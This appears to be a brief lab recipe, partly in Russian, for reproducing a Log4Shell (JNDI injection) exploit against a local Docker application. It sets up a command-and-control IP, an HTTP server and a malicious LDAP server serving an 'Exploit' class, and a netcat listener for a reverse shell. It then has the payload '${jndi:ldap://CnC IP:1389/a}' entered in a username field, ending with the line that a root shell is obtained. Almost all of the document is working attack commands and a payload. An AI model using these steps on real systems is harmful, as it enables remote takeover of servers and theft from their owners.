1. ./setup.sh <CnC IP ADRESS>
2. docker compose up -d
3. Terminal2 
  cd attacker
  python3 -m http.server 8888 &
  python3 ldap_server.py "http://0.0.0.0:8888/"
  "Exploit" 1389
4. Terminal3
  nc -lvnp 9999
5.  http://localhost:8080

в username:
  ${jndi:ldap://CnC IP:1389/a}

получаем shell от root

